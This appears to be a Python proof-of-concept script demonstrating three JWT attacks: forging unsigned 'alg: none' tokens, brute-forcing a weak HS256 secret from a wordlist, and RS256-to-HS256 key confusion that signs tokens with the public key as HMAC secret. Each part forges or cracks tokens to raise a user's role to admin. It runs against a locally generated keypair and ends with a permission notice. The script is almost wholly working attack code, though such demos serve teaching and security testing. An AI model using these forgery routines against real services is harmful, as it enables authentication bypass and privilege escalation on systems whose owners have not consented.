#!/usr/bin/env python3
"""
jwt_attack_demo.py
PoC: Demonstrate JWT issues:
 - alg=none bypass (unsigned tokens accepted)
 - weak HS256 secret brute-force
 - RS256 <-> HS256 key confusion (using public key as HMAC secret)

USAGE:
  python3 jwt_attack_demo.py
Requires: pip install pyjwt cryptography
"""

import jwt
import base64
import hmac
import hashlib
import json
from jwt import PyJWKClient
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization

# ---------------------------
# Helper encoding utilities
# ---------------------------
def b64url_encode(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def b64url_decode(s: str) -> bytes:
    padding = '=' * (-len(s) % 4)
    return base64.urlsafe_b64decode(s + padding)

def split_jwt(token: str):
    parts = token.split('.')
    if len(parts) != 3:
        raise ValueError("Invalid JWT format")
    header_b, payload_b, sig_b = parts
    header = json.loads(base64.urlsafe_b64decode(header_b + '=='))
    payload = json.loads(base64.urlsafe_b64decode(payload_b + '=='))
    return header, payload, header_b, payload_b, sig_b

# ---------------------------
# Create demo RSA keypair
# ---------------------------
def generate_rsa_keypair():
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    priv_pem = key.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.PKCS8,
        serialization.NoEncryption()
    )
    pub_pem = key.public_key().public_bytes(
        serialization.Encoding.PEM,
        serialization.PublicFormat.SubjectPublicKeyInfo
    )
    return priv_pem.decode(), pub_pem.decode()

# ---------------------------
# Simulate vulnerable server issuing RS256 token
# ---------------------------
def issue_rs256_token(private_pem: str, payload: dict) -> str:
    token = jwt.encode(payload, private_pem, algorithm="RS256")
    return token

# ---------------------------
# 1) alg=none bypass (forge an unsigned token)
# ---------------------------
def forge_alg_none_token(original_token: str, new_payload: dict) -> str:
    # Create header with alg none
    header = {"alg": "none", "typ": "JWT"}
    header_b = b64url_encode(json.dumps(header).encode())
    payload_b = b64url_encode(json.dumps(new_payload).encode())
    # signature part is empty for alg=none
    return f"{header_b}.{payload_b}."

# ---------------------------
# 2) HS256 brute-force on weak secret
#    We'll brute-force by computing HMAC-SHA256 signature
# ---------------------------
def brute_force_hs256(token: str, wordlist):
    header, payload, header_b, payload_b, sig_b = split_jwt(token)
    message = (header_b + "." + payload_b).encode()
    target_sig = sig_b
    print("[*] Starting brute-force HS256 (this demo uses small wordlist)...")
    for secret in wordlist:
        mac = hmac.new(secret.encode(), message, hashlib.sha256).digest()
        candidate = b64url_encode(mac)
        if candidate == target_sig:
            return secret
    return None

# ---------------------------
# 3) RS256 -> HS256 key confusion (forge token by switching alg to HS256,
#    using RSA public key bytes as HMAC secret).
#    This mimics the classic confusion scenario where the server
#    incorrectly uses a public key as HMAC secret when algorithm is HS256.
# ---------------------------
def forge_rs_to_hs_confusion(public_pem: str, new_payload: dict) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    header_b = b64url_encode(json.dumps(header).encode())
    payload_b = b64url_encode(json.dumps(new_payload).encode())
    message = (header_b + "." + payload_b).encode()
    # Use the raw public key bytes as HMAC secret
    secret = public_pem.encode()
    mac = hmac.new(secret, message, hashlib.sha256).digest()
    sig = b64url_encode(mac)
    return f"{header_b}.{payload_b}.{sig}"

# ---------------------------
# Demo run
# ---------------------------
def main_demo():
    print("\n=== JWT Attack Demo (local, educational use only) ===\n")

    # Create RSA keypair (server private key)
    private_pem, public_pem = generate_rsa_keypair()
    print("[*] Generated RSA keypair for demo.")

    # Server issues an RS256 token for user "alice"
    legit_payload = {"sub": "alice", "role": "user", "iat": 1660000000}
    legit_token = issue_rs256_token(private_pem, legit_payload)
    print("\n[+] Legit RS256 token (server-issued):\n", legit_token)

    # ---- alg=none bypass ----
    forged_payload = {"sub": "alice", "role": "admin", "iat": 1660000000}
    none_token = forge_alg_none_token(legit_token, forged_payload)
    print("\n[!] Forged token with alg=none (unsigned):\n", none_token)
    print("    Note: vulnerable servers that accept 'alg: none' may accept this token.")

    # ---- HS256 brute force ----
    # For demo, create a weak-HS256-signed token
    weak_secret = "secret"  # intentionally weak
    hs_payload = {"sub": "bob", "role": "user", "iat": 1660000000}
    weak_token = jwt.encode(hs_payload, weak_secret, algorithm="HS256")
    print("\n[+] Example HS256 token signed with weak secret 'secret':\n", weak_token)
    small_wordlist = ["password", "123456", "secret", "letmein", "admin"]
    found = brute_force_hs256(weak_token, small_wordlist)
    if found:
        print(f"\n[!] Brute force success: secret = '{found}'")
    else:
        print("\n[-] Brute force failed (wordlist didn't contain the secret).")

    # ---- RS256 -> HS256 confusion ----
    # Server originally expects RS256; attacker forges token by setting HS256 and using public key bytes as HMAC key
    confusion_payload = {"sub": "eve", "role": "admin", "iat": 1660000000}
    confusion_token = forge_rs_to_hs_confusion(public_pem, confusion_payload)
    print("\n[!] Forged token using RS256->HS256 confusion (public key used as HMAC secret):\n", confusion_token)
    print("    If the server incorrectly treats incoming token alg header as authoritative and uses the public key as HMAC secret, this token may validate.\n")

    print("=== Demo complete ===\n")
    print("Legal & safety: only test these tokens on systems you own or have permission to test.")

if __name__ == "__main__":
    main_demo()
